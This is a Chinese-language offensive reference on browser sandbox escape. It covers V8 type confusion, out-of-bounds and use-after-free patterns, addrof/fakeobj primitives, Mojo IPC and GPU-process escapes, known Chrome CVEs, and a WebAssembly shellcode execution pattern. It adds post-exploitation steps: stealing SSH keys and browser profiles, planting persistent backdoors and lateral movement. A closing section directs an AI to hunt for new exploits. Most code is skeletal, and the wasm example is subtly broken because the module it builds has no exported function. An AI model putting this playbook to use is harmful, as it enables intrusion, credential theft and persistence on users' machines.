# 浏览器沙箱逃逸参考

## 概述
覆盖 V8 JavaScript 引擎漏洞、Renderer 进程逃逸、浏览器进程逃逸到操作系统的技术。

---

## 一、V8 引擎漏洞利用

### 1. Type Confusion（类型混淆）

#### 原理
V8 的 JIT 编译器（TurboFan/Liftoff）在类型推断时可能错误假设对象类型，导致访问错误的内存布局。

#### 利用模式
```javascript
// 典型 type confusion 触发
function trigger(arr, idx) {
    // 让 TurboFan 认为 arr 是 PACKED_DOUBLE_ELEMENTS
    let val = arr[idx];
    // 实际 arr 可以是 PACKED_ELEMENTS
    // 导致将对象指针当作 double 值读取（信息泄漏）
    // 或将 double 值当作对象指针写入（任意地址写）
}

// 典型利用链:
// 1. 触发 type confusion → 任意读写原语
// 2. 泄漏对象地址（addrof）
// 3. 构造 fake object（fakeobj）
// 4. 创建 ArrayBuffer → 获得任意地址读写
// 5. 覆盖 WebAssembly RWX 页面 → 执行 shellcode

// addrof primitive: 获取对象在堆中的地址
function addrof(target) {
    let arr = [1.1, 2.2, 3.3];
    // ... 触发 type confusion
    // arr 的元素被当作 double 读取
    // 但实际存储的是 target 的指针
    return arr[0]; // 返回地址作为 double
}

// fakeobj primitive: 伪造对象
function fakeobj(addr) {
    let arr = [1.1, 2.2, 3.3];
    arr[0] = addr; // 将地址写入
    // ... 触发 type confusion
    // V8 认为 arr[0] 是元素指针
    return arr[0]; // 返回伪造的对象
}
```

### 2. OOB（越界读写）

```javascript
// 典型 OOB 触发
function trigger_oob() {
    let arr = new Array(10);
    arr.fill(1.1);
    // 漏洞: 数组长度检查被绕过
    // 可以读写 arr 边界外的内存
    
    // OOB read: 读取相邻对象的内存
    let leaked = arr[11]; // 越界
    
    // OOB write: 覆盖相邻对象的字段
    arr[11] = malicious_value;
}

// 利用 OOB 修改 Array length 或 Map
// 获得稳定的任意读写原语
```

### 3. Use-After-Free

```javascript
// V8 UAF 触发模式
function trigger_uaf() {
    let obj = {a: 1, b: 2};
    let ref = obj;
    
    // 释放 obj（但 ref 仍持有引用）
    // 通过 GC 或 explicit free 触发
    // ... 漏洞特定的释放触发
    
    // 重用已释放的内存
    let replacement = new ArrayBuffer(100);
    
    // 通过 ref 访问已释放但被 ArrayBuffer 重用的内存
    // 实现类型混淆
}
```

### 4. TurboFan 优化漏洞

```javascript
// TurboFan 编译器优化 bug
// 利用 JIT 编译器的错误优化假设
function trigger_turbofan(arr) {
    // 热点函数，触发 TurboFan 优化
    for (let i = 0; i < 100000; i++) {
        // TurboFan 可能假设 arr 的类型不变
        // 但实际可以在运行时改变
    }
    // 优化后的代码使用了错误的类型假设
    // 导致 type confusion
}
```

---

## 二、Renderer → Browser 进程逃逸

### 1. Mojo IPC 消息注入

#### 原理
Chromium 使用 Mojo IPC 在 Renderer 和 Browser 进程间通信。如果 Renderer 可以发送任意 Mojo 消息，可以触发 Browser 进程中的漏洞。

```javascript
// Mojo 接口枚举
// 通过 mojo.bindings 接口获取可用接口列表
const interfaceProvider = blink.mojom.InterfaceProvider.getRemote();
// 或直接构造 Mojo 消息

// 关键接口:
// - blink.mojom.Frame (导航、JavaScript 执行)
// - blink.mojom.Agent (渲染控制)
// - media.mojom.VideoDecoder (解码器访问)
// - network.mojom.URLLoader (网络请求)
```

### 2. 共享内存缓冲区操纵

```javascript
// 通过 SharedArrayBuffer 在 Renderer 和 Browser 间共享内存
// 如果能修改 Browser 进程正在读取的缓冲区
// 可以实现 TOCTOU 攻击

const sab = new SharedArrayBuffer(1024);
const view = new Uint8Array(sab);
// 在 Browser 读取缓冲区的同时修改
// 可以绕过浏览器的安全检查
```

### 3. 文件描述符传递

```javascript
// Mojo 支持通过消息传递文件描述符
// Renderer 可以请求 Browser 打开文件
// 如果能构造任意文件路径，可以读取敏感文件
```

---

## 三、Browser → 操作系统逃逸

### 1. Sandbox 策略绕过

```
Chromium 沙箱架构:
- Renderer: 最严格沙箱（Win: 沙箱 token, Linux: seccomp-BPF, Mac: seatbelt）
- GPU: 中等沙箱
- Browser: 无沙箱（但不直接处理不可信内容）

绕过路径:
1. 通过 Mojo 接口触发 Browser 进程漏洞
2. Browser 进程以完整权限运行 → 获得系统访问
```

### 2. GPU 进程逃逸

```
GPU 进程比 Renderer 沙箱更宽松:
- 访问 GPU 驱动（图形 API）
- 访问更多系统资源
- 通过 WebGL / WebGPU 触发 GPU 驱动漏洞
- GPU 驱动漏洞 → 内核代码执行
```

### 3. 特权提升

```bash
# 获取 Browser 进程的执行权限后:
# 1. 读取用户文件 (Documents, SSH keys, browser profiles)
# 2. 安装持久化后门 (startup items, scheduled tasks)
# 3. 横向移动 (访问网络资源)
```

---

## 四、已知 CVE 利用链

### CVE-2021-21224 (V8 Type Confusion)
```javascript
// V8 type confusion in Array.prototype.concat
// 触发条件: 数组元素类型在 concat 过程中变化
// 利用: addrof/fakeobj → 任意读写 → code execution
```

### CVE-2022-0609 (Chrome UAF Animation)
```
// UAF in animation lifecycle
// 通过精心构造的动画触发释放
// 重用释放的内存实现 type confusion
// 在野利用（朝鲜 APT 使用）
```

### CVE-2023-3079 (V8 Type Confusion)
```javascript
// V8 字符串处理中的 type confusion
// 通过 Intl API 触发
// 利用链类似: type confusion → 读写原语 → shellcode
```

---

## 五、Shellcode 执行模式

```javascript
// 浏览器中执行 shellcode 的通用模式:
// 1. 获得任意读写
// 2. 找到 WebAssembly RWX 页面
// 3. 将 shellcode 写入 RWX 页面
// 4. 调用 wasm 函数执行 shellcode

// WebAssembly RWX 页面利用
const wasm_code = new Uint8Array([
    0x00, 0x61, 0x73, 0x6d, 0x01, 0x00, 0x00, 0x00
]);
const wasm_module = new WebAssembly.Module(wasm_code);
const wasm_instance = new WebAssembly.Instance(wasm_module);
const wasm_func = wasm_instance.exports.main;

// RWX 页面地址
const rwx_page = addrof(wasm_instance) + offset;

// 写入 shellcode
write_to_addr(rwx_page, shellcode);

// 执行
wasm_func();
```

---

## AI 推理指引

当预定义技术不适用时：
1. **版本精确匹配** — 浏览器版本 → V8 版本 → 搜索对应漏洞
2. **新攻击面** — WebGPU、WebCodecs、WebTransport 等新 API
3. **AAR/AAW 寻找** — 即使不知道具体漏洞，寻找获得读写原语的方法
4. **JIT spray** — 利用 JIT 编译生成可预测的机器码布局
5. **GC 利用** — 利用垃圾回收器的并发特性触发竞争条件
